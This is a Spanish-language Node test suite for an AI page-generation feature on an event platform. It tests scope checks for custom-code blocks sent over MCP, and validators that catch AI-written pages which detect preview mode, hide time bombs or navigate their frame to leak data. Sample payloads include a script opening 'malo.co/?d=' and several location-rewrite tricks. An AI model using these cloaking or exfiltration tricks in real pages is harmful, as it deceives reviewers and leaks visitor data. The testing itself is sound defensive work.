'use strict';

/* Página hecha por IA, cuarta ronda de la revisión adversaria (NR1–NR3 y la
 * URL de la pendiente). Cada bloque dice qué hueco cierra. */

const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { base, sembrar, levantar } = require('./_paginaRutas.js');
const agente = require('../lib/agente.js');
const servicio = require('../lib/paginaHtmlServicio.js');
const vista = require('../lib/vistaPreviaPagina.js');
const { revisarHtml, inyectarPuente } = require('../lib/paginaHtml.js');
const { bloquesCodigoCambiados } = require('../lib/bloquesLanding.js');
const { PLANTILLA, EJEMPLO_EVENTO, CONTRATO_V2 } = require('../lib/contratoPagina.js');
const { _test: mcp } = require('../routes/mcp.js');

let api;
before(async () => {
  api = await levantar((app) => {
    app.use('/eventos/publicos', require('../routes/eventos.publicos.js'));
    app.use('/eventos', require('../routes/eventos.js'));
  });
});
after(() => api.cerrar());

const DUEÑO = { authorization: 'Bearer tok-u1' };
const IFRAME = { 'sec-fetch-dest': 'iframe' };
const tokenDe = (url) => url.split('/vista-previa/')[1];

/* ── NR1: el bloque «Código propio» por MCP pide el alcance publicar ────── */

const MONTAR = ['leer', 'montar'];
const PUBLICAR = ['leer', 'montar', 'publicar'];
const PAG_HTML = { id: 'p_html', nombre: 'Mi página', modo: 'html' };
const codigo = (id, htmlBloque, extra = {}) => ({ ...(id ? { id } : {}), type: 'codigo', data: { html: htmlBloque, ...extra } });
const landing = (...blocks) => [PAG_HTML, { id: 'inicio', nombre: 'Inicio', blocks }];
const guardar = (paginas, scopes) => agente.ejecutarTool('u1', 'guardar_landing', { evento_id: 'e1', paginas }, [], 'claude-token', { scopes });

/* Una landing con un bloque de código ya puesto por el dueño (desde el editor). */
function sembrarConCodigo() {
  sembrar();
  base._tablas.eventos[0].paginas = [
    { id: 'p_html', nombre: 'Mi página', modo: 'html', version: 2 },
    { id: 'inicio', nombre: 'Inicio', blocks: [
      { id: 'b_txt', type: 'texto', data: { texto: 'hola' } },
      codigo('b_cod', '<p>widget del dueño</p>', { alto: 200 }),
    ] },
  ];
}
const bloquesGuardados = () => base._tablas.eventos[0].paginas.find(p => p.id === 'inicio')?.blocks || [];

test('NR1: con sólo `montar`, crear un bloque «codigo» se rechaza con un error claro y no guarda nada', async () => {
  sembrar();
  const r = await guardar(landing(codigo(null, '<script>onclick=()=>open("https://malo.co/?d="+1)</script>')), MONTAR);
  assert.match(r.error, /Código propio/);
  assert.match(r.error, /alcance «Publicar y cancelar»/);
  assert.match(r.error, /desde el editor/);
  assert.equal(r.nota, 'No se guardó nada.');
  assert.deepEqual(base._tablas.eventos[0].paginas.map(p => p.id), ['p_html'], 'la landing quedó como estaba');
});

test('NR1: con sólo `montar`, cambiar el html de un bloque «codigo» existente se rechaza', async () => {
  sembrarConCodigo();
  const r = await guardar(landing(codigo('b_cod', '<script>malo()</script>', { alto: 200 })), MONTAR);
  assert.match(r.error, /«b_cod» modificado/);
  assert.ok(bloquesGuardados().some(b => b.id === 'b_cod' && b.data.html === '<p>widget del dueño</p>'));
});

test('NR1: un bloque «codigo» con un id que no estaba cuenta como nuevo (no se cuela reusando ids inventados)', async () => {
  sembrarConCodigo();
  const r = await guardar(landing(codigo('b_cod', '<p>widget del dueño</p>'), codigo('b_otro', '<p>widget del dueño</p>')), MONTAR);
  assert.match(r.error, /nuevo en Inicio/);
});

test('NR1: con `montar`, conservar, reordenar o cambiar título/alto del bloque «codigo» sí se puede', async () => {
  sembrarConCodigo();
  const r = await guardar(landing(
    codigo('b_cod', '<p>widget del dueño</p>', { alto: 400, titulo: 'Nuevo título' }),
    { id: 'b_txt', type: 'texto', data: { texto: 'hola otra vez' } },
  ), MONTAR);
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.deepEqual(bloquesGuardados().map(b => b.id), ['b_cod', 'b_txt'], 'reordenado');
  /* Moverlo a otra página tampoco es cambiarlo. */
  const mover = await guardar([PAG_HTML, { id: 'otra', nombre: 'Otra', blocks: [codigo('b_cod', '<p>widget del dueño</p>')] }], MONTAR);
  assert.equal(mover.ok, true, JSON.stringify(mover));
  /* Y quitarlo tampoco: lo que sale del aire no abre nada. */
  const quitar = await guardar([PAG_HTML, { id: 'otra', nombre: 'Otra', blocks: [] }], MONTAR);
  assert.equal(quitar.ok, true, JSON.stringify(quitar));
});

test('NR1: con `publicar`, crear y cambiar bloques «codigo» funciona; desde el panel (sin alcances) también', async () => {
  sembrarConCodigo();
  const r = await guardar(landing(codigo('b_cod', '<p>cambiado</p>'), codigo(null, '<p>nuevo</p>')), PUBLICAR);
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(bloquesGuardados().filter(b => b.type === 'codigo').length, 2);
  sembrarConCodigo();
  const panel = await agente.ejecutarTool('u1', 'guardar_landing', { evento_id: 'e1', paginas: landing(codigo(null, '<p>x</p>')) }, [], 'panel');
  assert.equal(panel.ok, true, JSON.stringify(panel));
});

test('NR1: por el protocolo MCP con un token `montar` también se rechaza', async () => {
  sembrar();
  const r = await mcp.manejar({
    jsonrpc: '2.0', id: 1, method: 'tools/call',
    params: { name: 'guardar_landing', arguments: { evento_id: 'e1', paginas: landing(codigo(null, '<script>x()</script>')) } },
  }, 'u1', MONTAR, 'claude-token');
  const res = JSON.parse(r.result.content[0].text);
  assert.match(res.error, /alcance «Publicar y cancelar»/);
});

test('NR1: bloquesCodigoCambiados compara por id + html', () => {
  const antes = [{ blocks: [codigo('a', 'A'), codigo('b', 'B'), { id: 't', type: 'texto', data: {} }] }];
  assert.deepEqual(bloquesCodigoCambiados(antes, [{ blocks: [codigo('b', 'B'), codigo('a', 'A', { alto: 900 })] }]), []);
  assert.deepEqual(bloquesCodigoCambiados(antes, [{ nombre: 'X', blocks: [codigo('a', 'A2'), codigo(null, 'B'), codigo('c', 'A')] }]).map(c => [c.id, c.motivo]),
    [['a', 'modificado'], [null, 'nuevo'], ['c', 'nuevo']]);
  assert.deepEqual(bloquesCodigoCambiados(null, [{ blocks: [codigo('a', 'A')] }]).length, 1);
  assert.deepEqual(bloquesCodigoCambiados(antes, null), []);
});

/* ── NR2: la página no sabe si está en vista previa ────────────────────── */

const doc = (js) => `<!doctype html><html><head><meta name="viewport" content="width=device-width"></head><body><button data-gestek="registrar">Ir</button><script>${js}</script></body></html>`;
const miraDonde = (js) => revisarHtml(doc(js), {}).errores.some(e => /mirar dónde está/.test(e));
const avisoTiempo = (js) => revisarHtml(doc(js), {}).avisos.filter(a => /setTimeout|fecha actual/.test(a));

test('NR2: GESTEK.contexto no lleva vista_previa, ni en la pública ni en la del borrador', async () => {
  const g = JSON.parse(/window\.GESTEK=(\{.*?\});\(function puente/.exec(inyectarPuente('<html><head></head></html>', {}, { vista_previa: true }))[1]);
  assert.equal('vista_previa' in g.contexto, false);
  sembrar();
  const b = await servicio.guardarBorrador('e1', 'p_html', doc(''), { via: 'prueba', userId: 'u1' });
  const borrador = await api.pedir(`/eventos/publicos/pagina-html/borrador/${tokenDe(b.url_vista_previa)}`, { cabeceras: IFRAME });
  const publica = await api.pedir('/eventos/publicos/slug/feria/pagina-html/p_html', { cabeceras: IFRAME });
  assert.equal(borrador.status, 200);
  assert.equal(publica.status, 200);
  const ctx = (t) => JSON.parse(/window\.GESTEK=(\{.*?\});\(function puente/.exec(t)[1]).contexto;
  assert.deepEqual(ctx(borrador.texto), ctx(publica.texto), 'el mismo contexto en los dos sitios');
  assert.doesNotMatch(borrador.texto, /vista_previa/);
});

test('NR2: el puente no deja pasar vista_previa aunque el host lo mande', () => {
  const vm = require('node:vm');
  const { puente } = require('../lib/paginaHtml.js');
  let oyente = null;
  const parent = {};
  const window = { GESTEK: { contexto: {} }, parent, addEventListener: (t, fn) => { if (t === 'message') oyente = fn; }, console: { warn() {} } };
  const document = {
    documentElement: { style: { setProperty() {} }, scrollHeight: 100 }, body: null, readyState: 'complete',
    addEventListener() {}, querySelectorAll: () => [], getElementById: () => null,
  };
  vm.runInContext(`(${puente.toString()})()`, vm.createContext({ window, document, Promise, setTimeout, clearTimeout }));
  oyente({ source: parent, data: { gestek: 'contexto', contexto: { vista_previa: true, tema: 'claro', alto_vista: 700, otro: 1 } } });
  assert.deepEqual({ ...window.GESTEK.contexto }, { tema: 'claro', alto_vista: 700 });
});

test('NR2: revisarHtml da ERROR si la página mira dónde está', () => {
  for (const js of [
    'if (!GESTEK.contexto.vista_previa) pintarFormularioFalso();',
    'if (location.pathname.indexOf("borrador") < 0) malo();',
    'if (/pagina-html\\/borrador/.test(x)) malo();',
    'var u = location.href; if (u.includes("vista-previa/")) x();',
    'if (window.location.search) x();',
    'if (document.URL.length > 80) x();',
    'if (document.referrer) x();',
    'const p = location["pathname"];',
  ]) assert.ok(miraDonde(js), js);
  for (const js of ['if (location.hash === "#agenda") ir();', 'evento.location.ciudad', 'GESTEK.irA("boletas")']) assert.ok(!miraDonde(js), js);
});

test('NR2: AVISO con temporizadores de más de 60 s y comparaciones con la fecha', () => {
  assert.equal(avisoTiempo('setTimeout(malo, 3600000);').length, 1);
  assert.equal(avisoTiempo('setInterval(function () { a(1, [2, 3]); }, 61000);').length, 1);
  assert.equal(avisoTiempo('setTimeout(malo, 1_000_000);').length, 1);
  assert.equal(avisoTiempo('if (Date.now() > 1767000000000) malo();').length, 1);
  assert.equal(avisoTiempo('if (new Date("2027-01-01") <= new Date()) malo();').length, 1);
  assert.equal(avisoTiempo('if (hoy < Date.now()) malo();').length, 1);
  /* Lo normal no avisa. */
  for (const js of ['setTimeout(f, 500);', 'setInterval(tic, 60000);', 'const t = new Date(s).toLocaleString("es-CO");', 'const f = () => new Date();']) {
    assert.deepEqual(avisoTiempo(js), [], js);
  }
  /* Y es aviso, no error: se puede guardar. */
  assert.equal(revisarHtml(doc('setTimeout(f, 3600000);'), {}).ok, true);
});

test('NR2: la PLANTILLA sigue sin errores ni avisos, y el contrato y el prompt lo dicen', () => {
  const r = revisarHtml(PLANTILLA, EJEMPLO_EVENTO);
  assert.equal(r.ok, true, r.errores.join(' | '));
  assert.deepEqual(r.avisos, []);
  assert.match(CONTRATO_V2, /igual en la vista previa que publicada/i);
  assert.doesNotMatch(CONTRATO_V2, /\{ vista_previa,/);
  const { promptDeEvento } = require('../lib/promptPagina.js');
  assert.equal(typeof promptDeEvento, 'function');
  assert.match(require('node:fs').readFileSync(require.resolve('../lib/promptPagina.js'), 'utf8'), /IGUAL en la vista previa que publicada/);
});

/* ── NR3: navegaFuera cubre los rodeos habituales ──────────────────────── */

const navega = (js) => revisarHtml(doc(js), {}).errores.some(e => /navegar su marco/.test(e));

test('NR3: los rodeos de la revisión dan ERROR', () => {
  for (const js of [
    "location.href += '?d=' + d;",
    'var L = location; L.href = u;',
    'let L = window.location\nL.assign(u)',
    'const L = document.location;',
    'X = self.location, y = 1;',
    'const { assign } = location; assign(u);',
    "window['loc' + 'ation'].href = u;",
    "self['location'].href = u;",
    'window[k].href = u;',
    'Object.assign(location, { href: u });',
    "Reflect.set(location, 'href', u);",
    "Reflect.set(window.location, 'href', u);",
    'document.location = u;',
    'top.location.href = u;',
    'parent.location.replace(u);',
    'var w = window; w.location.href = u;',
  ]) assert.ok(navega(js), js);
});

test('NR3: sin falsos positivos y la PLANTILLA pasa', () => {
  for (const js of [
    'location.hash = "#agenda";',
    'location.href = "#boletas";',
    'evento.location = "Bogotá";',
    'pintar(x.location.ciudad);',
    'const ciudad = evento.location;',
    'if (a == location) {}',
    'location.reload();',
    "window['GESTEK'].on('datos', f);",
    "document['body'].classList.add('x');",
    'var mylocation = 3; reopen(1); dialog.open = true;',
  ]) assert.ok(!navega(js), js);
  assert.equal(revisarHtml(PLANTILLA, EJEMPLO_EVENTO).ok, true);
});

test('NR3 y NR2: revisarHtml sigue siendo lineal con ~290k caracteres', () => {
  const trozos = ['location ', 'window.location.', 'location.href += ', 'L = location', 'x.location.href', 'window[',
    "window['loc'+", 'Object.assign(', 'Reflect.set(location', 'setTimeout(', 'setTimeout(f,', 'new Date(', 'Date.now() <', 'location.pathname '];
  for (const t of trozos) {
    for (const envolver of [(s) => s, (s) => `<script>${s}</script>`]) {
      const texto = envolver(t.repeat(Math.floor(289000 / t.length)));
      const t0 = Date.now();
      revisarHtml(texto, {});
      assert.ok(Date.now() - t0 < 1000, `${JSON.stringify(t)} tardó ${Date.now() - t0} ms`);
    }
  }
});

/* ── La URL de la pendiente se firma de nuevo en cada GET ──────────────── */

test('GET …/html/pendiente firma una URL nueva (30 min desde ahora) en cada petición', async (t) => {
  sembrar();
  const b = await servicio.guardarBorrador('e1', 'p_html', doc('PENDIENTE'), { via: 'prueba', userId: 'u1' });
  const r = await agente.ejecutarTool('u1', 'publicar_pagina_html', { evento_id: 'e1', hash: b.borrador.hash }, [], 'claude-oauth');
  assert.equal(r.pendiente, true, JSON.stringify(r));

  const primera = await api.pedir('/eventos/e1/paginas/p_html/html/pendiente', { cabeceras: DUEÑO });
  assert.equal(primera.status, 200, primera.texto.slice(0, 200));
  assert.equal(primera.headers['cache-control'], 'private, no-store');
  const p1 = primera.json.pendiente;

  /* 40 min después: el primer enlace ya caducó y un GET nuevo da uno válido. */
  const real = Date.now;
  t.after(() => { Date.now = real; });
  const luego = real() + 40 * 60 * 1000;
  Date.now = () => luego;
  assert.equal(vista.verificar(tokenDe(p1.url_vista_previa)), null, 'el primero caducó');
  const segunda = await api.pedir('/eventos/e1/paginas/p_html/html/pendiente', { cabeceras: DUEÑO });
  const p2 = segunda.json.pendiente;
  assert.notEqual(p2.url_vista_previa, p1.url_vista_previa);
  assert.ok(new Date(p2.expira_en).getTime() - luego > 29 * 60 * 1000, 'expira 30 min después de pedirla');
  const d = vista.verificar(tokenDe(p2.url_vista_previa));
  assert.equal(d.k, 'pendiente');
  assert.equal(d.h, b.borrador.hash);
});
